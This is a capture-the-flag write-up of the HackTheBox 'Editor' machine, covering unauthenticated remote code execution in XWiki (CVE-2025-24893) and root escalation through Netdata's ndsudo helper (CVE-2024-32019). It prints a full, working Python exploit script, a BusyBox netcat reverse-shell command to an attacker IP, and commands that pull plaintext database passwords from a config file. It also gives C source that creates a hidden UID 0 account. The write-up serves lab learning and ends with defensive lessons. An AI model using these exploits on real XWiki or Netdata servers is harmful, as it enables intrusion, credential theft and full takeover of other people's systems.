# Editor — HackTheBox Write-Up
![](images/1.png)
**Platform:** HackTheBox  
**Machine:** Editor  
**Difficulty:** Easy  
**Operating System:** Linux  
**Main Vulnerabilities:** CVE-2025-24893 — XWiki Unauthenticated RCE, CVE-2024-32019 — Netdata Privilege Escalation

> **Disclaimer:** This write-up is intended for educational purposes and authorized lab environments only. Do not use these techniques against systems without explicit permission.

> **Source attribution:** This write-up is based on research originally published by Axura. Original source: https://4xura.com/writeups-for-ctfs/htb-writeup-editor/  
> Original license: CC BY-NC-SA 4.0. The original author must be credited. Non-commercial and ShareAlike terms apply.

---
![](images/2.png)
## 1. Reconnaissance

### Port Scanning

I started by performing a full TCP port scan to identify the services exposed by the target.

```bash
iamwhoiam@stp369:~/HTB/Editor$ rustscan -a <TARGET_IP> --ulimit 2000 -r 1-65535 -- -A -sC -Pn
```

The scan identified three open TCP ports:

| Port | Service | Version / Details |
|---|---|---|
| 22 | SSH | OpenSSH 8.9p1 Ubuntu |
| 80 | HTTP | nginx 1.18.0 |
| 8080 | HTTP | Jetty 10.0.20 / XWiki |

The most interesting service was running on port **8080**, where the scan identified an XWiki installation.

The `robots.txt` file also revealed several XWiki application endpoints, including paths related to editing, uploading, deleting, and managing wiki content.

The combination of XWiki and its exposed application endpoints made the web service worth investigating further.

## 2. Web Enumeration

### Port 80 — SimplistCode Pro

Opening the target's HTTP service on port 80 displayed a code-editor application named **SimplistCode Pro**.

While exploring the website, I discovered a subdomain:

```text
wiki.editor.htb
```

I added the discovered hostname to the local hosts file.

```bash
iamwhoiam@stp369:~/HTB/Editor$ echo "<TARGET_IP> editor.htb wiki.editor.htb" | sudo tee -a /etc/hosts
```

Visiting `wiki.editor.htb` redirected me to the XWiki application running behind nginx.

### Identifying the Web Technologies

I used WhatWeb to inspect the HTTP services.

```bash
iamwhoiam@stp369:~/HTB/Editor$ whatweb http://<TARGET_IP>:8080
```

The service returned redirects leading to the XWiki application.

I also checked the discovered hostname:

```bash
iamwhoiam@stp369:~/HTB/Editor$ whatweb http://wiki.editor.htb
```

The results showed that nginx was acting as a frontend for the XWiki application.

The environment appeared to use the following components:

- nginx 1.18.0
- Jetty 10.0.20
- XWiki 15.10.8

The version information was particularly interesting because older XWiki releases were affected by multiple security vulnerabilities.

---

## 3. Initial Access — CVE-2025-24893

### Understanding the Vulnerability

During the investigation, I identified **CVE-2025-24893**, an unauthenticated Remote Code Execution vulnerability affecting vulnerable XWiki versions.

The vulnerability exists in the `SolrSearch` macro, specifically in the RSS output functionality.

The affected versions include XWiki versions earlier than 15.10.11.

The vulnerable request uses the following endpoint:

```text
/xwiki/bin/get/Main/SolrSearch
```

The important parameter is:

```text
media=rss
```

When this parameter is supplied, XWiki processes the request through its RSS rendering functionality.

The `text` parameter is incorporated into the generated RSS feed. The resulting content is subsequently processed by XWiki's rendering engine.

Because the input is not handled safely in this rendering path, specially crafted wiki syntax can be interpreted as a Groovy macro.

This creates a second-order injection scenario that can lead to unauthenticated code execution.

### Vulnerable Request Structure

The general request format is:

```http
GET /xwiki/bin/get/Main/SolrSearch?media=rss&text=PAYLOAD
```

The injected content uses XWiki's macro syntax:

```text
}}}{{async async=false}}{{groovy}}
println("PWN:" + (23+19))
{{/groovy}}{{/async}}
```

The important part is that the request must reach the RSS rendering branch. Without `media=rss`, the vulnerable processing path is not triggered.

### Exploitation Using a Python PoC

A modified proof-of-concept script can be used to test the vulnerability and execute commands.

Create the exploit script:

```bash
iamwhoiam@stp369:~/HTB/Editor$ nano CVE-2025-24893.py
```

Add the following code:

```python
#!/usr/bin/env python3

import argparse
import sys
import requests
import html
import urllib.parse as up


def choose_base(url, timeout, verify):
    if url.startswith("http"):
        try:
            r = requests.get(
                url,
                timeout=timeout,
                allow_redirects=True,
                verify=verify
            )
            return url if r.status_code < 400 else None
        except requests.RequestException:
            return None

    for scheme in ("https://", "http://"):
        try:
            r = requests.get(
                f"{scheme}{url}",
                timeout=timeout,
                allow_redirects=True,
                verify=verify
            )

            if r.status_code < 400:
                return f"{scheme}{url}"

        except requests.RequestException:
            pass

    return None


def build_payload(cmd):
    groovy = f'println("{cmd}".execute().text)'

    wrapped = (
        '}}}{{async async=false}}{{groovy}}'
        + groovy +
        '{{/groovy}}{{/async}}'
    )

    return up.quote(wrapped, safe="")


def exploit(base, cmd, timeout, session):
    payload = build_payload(cmd)

    url = (
        f"{base}/bin/get/Main/SolrSearch"
        f"?media=rss&text={payload}"
    )

    print(f"[+] Request: {url}")

    return session.get(url, timeout=timeout)


def detect_vuln(base, timeout, session):
    test_groovy = (
        'println("Exploit Successful! Result: " + (13 + 37))'
    )

    test_marker = "Exploit Successful! Result: 50"

    payload = (
        '}}}{{async async=false}}{{groovy}}'
        + test_groovy +
        '{{/groovy}}{{/async}}'
    )

    test_url = (
        f"{base}/bin/get/Main/SolrSearch"
        f"?media=rss&text={up.quote(payload, safe='')}"
    )

    print("[*] Checking target...")

    response = session.get(test_url, timeout=timeout)

    return test_marker in html.unescape(response.text)


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2025-24893 XWiki RCE"
    )

    parser.add_argument(
        "target",
        help="Target hostname or URL"
    )

    parser.add_argument(
        "-c",
        "--cmd",
        default="id",
        help="Command to execute"
    )

    parser.add_argument(
        "--timeout",
        type=int,
        default=10
    )

    parser.add_argument(
        "--proxy",
        help="HTTP proxy"
    )

    parser.add_argument(
        "--insecure",
        action="store_true"
    )

    args = parser.parse_args()

    session = requests.Session()

    if args.proxy:
        session.proxies.update({
            "http": args.proxy,
            "https": args.proxy
        })

    base = choose_base(
        args.target,
        args.timeout,
        verify=not args.insecure
    )

    if not base:
        print("[!] Target is unreachable")
        sys.exit(1)

    print(f"[+] Base URL: {base}")

    print("[*] Testing vulnerability...")

    if not detect_vuln(base, args.timeout, session):
        print("[!] Target may be patched or not vulnerable")
        sys.exit(2)

    print("[+] Vulnerability detected")

    try:
        response = exploit(
            base,
            args.cmd,
            args.timeout,
            session
        )

        if response.status_code == 200:
            print("[+] HTTP request completed")
            print(response.text)
        else:
            print(
                f"[!] Unexpected HTTP status: "
                f"{response.status_code}"
            )

    except requests.RequestException as error:
        print(f"[!] Request failed: {error}")
        sys.exit(3)


if __name__ == "__main__":
    main()
```

### Testing Command Execution

First, I tested whether commands could be executed on the target.

```bash
iamwhoiam@stp369:~/HTB/Editor$ python3 CVE-2025-24893.py http://wiki.editor.htb/xwiki -c 'cat /etc/passwd'
```

The response confirmed that the injected command was being processed.

I then checked the available binaries to identify a suitable way to establish a reverse shell.

```bash
iamwhoiam@stp369:~/HTB/Editor$ python3 CVE-2025-24893.py http://wiki.editor.htb/xwiki -c 'ls -1 /bin'
```

The output showed that both `nc` and `busybox` were available.

### Getting a Reverse Shell

I started a Netcat listener on my attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Editor$ nc -lvnp 4444
```

Next, I used the vulnerable endpoint to execute a BusyBox Netcat reverse-shell command.

```bash
iamwhoiam@stp369:~/HTB/Editor$ python3 CVE-2025-24893.py http://wiki.editor.htb/xwiki -c '/bin/busybox nc <ATTACKER_IP> 4444 -e sh'
```

The listener received a connection, providing an initial shell on the target.

```text
xwiki@editor:~$
```

**Initial access was obtained as the `xwiki` user.**

---

## 4. User Enumeration

After obtaining the initial shell, I started examining the system to identify possible ways to move to another local account.

### Checking Host Information

I first inspected the hostname mappings.

```bash
xwiki@editor:~$ getent hosts
```

Relevant output:

```text
127.0.0.1       localhost
127.0.1.1       editor editor.htb wiki.editor.htb
127.0.0.1       ip6-localhost ip6-loopback
```

Next, I checked the network interfaces.

```bash
xwiki@editor:~$ ip a
```

The output showed the target's internal network configuration:

```text
eth0:
    inet 10.129.183.16/16

docker0:
    inet 172.17.0.1/16
```

This indicated that the XWiki application was running inside a Dockerized environment.

### Looking for Sensitive Configuration Files

Since XWiki relies on Hibernate for database connectivity, its configuration files were a good place to investigate.

Some useful locations include:

| File or Directory | Why it is interesting |
|---|---|
| `/etc/xwiki/hibernate.cfg.xml` | Database connection settings and credentials |
| `/etc/xwiki/xwiki.cfg` | Authentication and application configuration |
| `/etc/xwiki/xwiki.properties` | Application properties and possible SMTP settings |
| `/etc/xwiki/xwiki.authentication.properties` | Authentication configuration |
| `/var/lib/xwiki/data` | Wiki data, attachments and application files |
| `/var/lib/xwiki` | Application-related files |
| `/etc/default/xwiki` | Service startup configuration |

### Process Enumeration

I also examined the output from LinPEAS.

One interesting observation was that `/etc/fstab` used `hidepid=2`, which restricted visibility into processes belonging to other users.

The XWiki Java process was running with the following arguments:

```text
java
-Dxwiki.data.dir=/var/lib/xwiki/data
-Djetty.home=jetty
-Djetty.base=.
-Djetty.http.port=8080
-jar jetty/start.jar
```

### Identifying Local Services

The active-port enumeration revealed several services listening only on localhost.

```text
127.0.0.1:33060
127.0.0.1:3306
127.0.0.1:8125
127.0.0.1:19999
127.0.0.53:53
```

The most interesting discovery was **Netdata**, listening on port `19999`.

This service would become important during privilege escalation.

### Extracting Database Credentials

I inspected the Hibernate configuration file and searched for database passwords.

```bash
xwiki@editor:/tmp$ cat /etc/xwiki/hibernate.cfg.xml | grep pass
```

The output contained several password entries:

```xml
<property name="hibernate.connection.password">theEd1t0rTeam99</property>
<property name="hibernate.connection.password">xwiki</property>
<property name="hibernate.connection.password">xwiki</property>
<property name="hibernate.connection.password"></property>
<property name="hibernate.connection.password">xwiki</property>
<property name="hibernate.connection.password">xwiki</property>
<property name="hibernate.connection.password"></property>
```

The password `theEd1t0rTeam99` appeared to be particularly interesting.

### SSH Access as Oliver

I tested the discovered password against the `oliver` account over SSH.

```bash
iamwhoiam@stp369:~/HTB/Editor$ ssh oliver@editor.htb
```

When prompted, I entered:

```text
Password: theEd1t0rTeam99
```

The credentials were accepted, giving me access as `oliver`.

```text
oliver@editor:~$
```

At this stage, the user-level access had been obtained.

---

## 5. Privilege Escalation — Netdata

### Discovering Netdata

During the earlier enumeration, Netdata was identified as a locally accessible service on port `19999`.

Netdata is a system-monitoring platform that provides a web dashboard and collects information about system activity.

I confirmed the service was still listening by checking the active network connections.

```bash
oliver@editor:~$ netstat -lantp
```

Relevant output:

```text
127.0.0.1:33060
0.0.0.0:22
0.0.0.0:80
127.0.0.1:3306
127.0.0.1:8125
127.0.0.1:19999
```

Because Netdata was bound to localhost, I used SSH port forwarding to access its dashboard from my attacker machine.

### Forwarding the Netdata Port

```bash
iamwhoiam@stp369:~/HTB/Editor$ ssh -L 19999:127.0.0.1:19999 oliver@editor.htb
```

I could then access the dashboard through:

```text
http://127.0.0.1:19999
```

The dashboard indicated that the installed Netdata version was `1.45.2`.

This version was affected by **CVE-2024-32019**, a privilege-escalation vulnerability involving the `ndsudo` helper.

### Understanding CVE-2024-32019

The vulnerable Netdata component is called `ndsudo`.

It is designed to execute a restricted set of system commands with elevated privileges.

The problem is that the vulnerable implementation searches for the required executable using the caller-controlled `PATH` environment variable.

If the helper is installed with SUID permissions, an attacker may be able to supply a malicious executable with the expected name and have it executed with elevated privileges.

### Checking the Netdata Version

I verified the installed version using the full binary path.

```bash
oliver@editor:~$ /opt/netdata/bin/netdata -W buildinfo
```

Relevant output:

```text
Netdata Version: v1.45.2
Installation Type: manual-static
Package Architecture: x86_64
```

### Checking the ndsudo Binary

Next, I inspected the Netdata plugin directory.

```bash
oliver@editor:~$ ls -l /opt/netdata/usr/libexec/netdata/plugins.d | grep -E 'ndsudo|sudo'
```

The `ndsudo` binary was present.

I checked its permissions:

```bash
oliver@editor:~$ stat -c '%A %n' /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo
```

Output:

```text
-rwsr-x--- /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo
```

The `s` character in the owner permission field confirmed that the SUID bit was enabled.

### Inspecting Supported Commands

I checked the helper's usage information.

```bash
oliver@editor:~$ /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo -h
```

The helper supported a limited collection of commands, including:

| Command | Expected executable |
|---|---|
| `nvme-list` | `nvme` |
| `nvme-smart-log` | `nvme` |
| `megacli-disk-info` | `megacli`, `MegaCli` |
| `megacli-battery-info` | `megacli`, `MegaCli` |
| `arcconf-ld-info` | `arcconf` |
| `arcconf-pd-info` | `arcconf` |

The important detail was that `ndsudo` searched the system `PATH` to locate these executables.

This made `nvme-list` a suitable command for testing the PATH hijacking technique.

---

## 6. Exploiting the PATH Hijacking

The objective was to create a replacement executable named `nvme`.

When `ndsudo` attempted to execute `nvme` through the modified `PATH`, it would run our replacement instead of the legitimate binary.

The supplied exploit creates an additional account with UID 0 and GID 0.

### Generating a Password Hash

On the attacker machine, I generated a SHA-512 password hash.

```bash
iamwhoiam@stp369:~/HTB/Editor$ openssl passwd -6 'Axura4sure~'
```

The resulting hash was:

```text
$6$E/1Vun2xYDe7gV8P$2.XSFy9oBNQG9Y5JQQ.tfzCdbO9ZYWkXX9OPbrp872RkW7slq.Al.S9QhBHlsQuJqZ766hBUvTfMA11oMfh0J.
```

### Creating the Malicious C Program

I created a C program that invokes `useradd` with UID 0 and GID 0.

```bash
iamwhoiam@stp369:~/HTB/Editor$ nano pwn.c
```

The source code:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

int main(void) {

    if (setgid(0) != 0 || setuid(0) != 0) {
        perror("setuid / setgid");
        exit(EXIT_FAILURE);
    }

    execl(
        "/usr/sbin/useradd",
        "useradd",
        "-u", "0",
        "-o",
        "-g", "0",
        "-M",
        "-s", "/bin/bash",
        "-p",
        "$6$E/1Vun2xYDe7gV8P$2.XSFy9oBNQG9Y5JQQ.tfzCdbO9ZYWkXX9OPbrp872RkW7slq.Al.S9QhBHlsQuJqZ766hBUvTfMA11oMfh0J.",
        "axura",
        (char *)NULL
    );

    perror("execl");
    return EXIT_FAILURE;
}
```

### Compiling the Program

I compiled the source code statically and named the output binary `nvme`.

```bash
iamwhoiam@stp369:~/HTB/Editor$ gcc -o nvme -g -O0 -static pwn.c
```

The resulting binary needed to be transferred to the target machine.

### Uploading the Binary

The original procedure requires the compiled executable to be placed in a directory controlled by `oliver`.

After transferring it, I made it executable:

```bash
oliver@editor:~$ chmod +x nvme
```

### Triggering the Vulnerability

Finally, I modified the `PATH` variable so that the current directory would be searched first.

Then I executed the SUID `ndsudo` helper with the `nvme-list` option.

```bash
oliver@editor:~$ PATH=/home/oliver /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list
```

Because the helper resolves the `nvme` executable using the supplied `PATH`, it executes the malicious binary.

The program creates the `axura` account with UID 0 and GID 0.

### Obtaining Root Access

I switched to the newly created account:

```bash
oliver@editor:~$ su axura
```

The password used was:

```text
Axura4sure~
```

The account has UID 0, which provides root-level privileges.

```bash
axura@editor:~# id
```

The expected result identifies UID 0 and GID 0.

**Root access obtained.**


![](images/3.png)

## 7. Attack Chain Summary

| Stage | Technique | Result |
|---|---|---|
| Reconnaissance | RustScan and Nmap | Identified SSH, nginx and Jetty |
| Web enumeration | Subdomain discovery | Found `wiki.editor.htb` |
| Initial access | CVE-2025-24893 | Unauthenticated XWiki RCE |
| Shell access | BusyBox Netcat | Shell as `xwiki` |
| Credential discovery | Hibernate configuration | Found Oliver's password |
| User access | SSH password reuse | Access as `oliver` |
| Privilege escalation | CVE-2024-32019 | SUID `ndsudo` PATH hijacking |
| Root access | UID 0 account creation | Root-level access |

## 8. Security Lessons

This machine demonstrates how multiple small security weaknesses can combine into a complete system compromise.

**Important defensive measures:**

1. Keep XWiki updated to a release that includes the fix for CVE-2025-24893.
2. Validate and safely encode user-controlled content before rendering RSS feeds or other dynamic output.
3. Avoid storing reusable plaintext credentials in application configuration files.
4. Use separate, strong credentials for database accounts and Linux users.
5. Restrict access to internal monitoring services such as Netdata.
6. Keep Netdata updated and remove unnecessary SUID permissions from helper binaries.
7. Avoid executing privileged commands through attacker-controlled `PATH` values.
8. Audit SUID binaries and review their executable lookup behavior.

---

**Conclusion**

The Editor machine involved two major vulnerabilities. Initial access was achieved through an unauthenticated XWiki Remote Code Execution vulnerability, CVE-2025-24893. After obtaining a shell as `xwiki`, credentials found in the Hibernate configuration allowed access to the `oliver` account.

Privilege escalation was then achieved through the vulnerable Netdata `ndsudo` helper, using PATH hijacking associated with CVE-2024-32019.

The machine highlights the importance of patch management, secure credential storage, and careful handling of privileged helper programs.
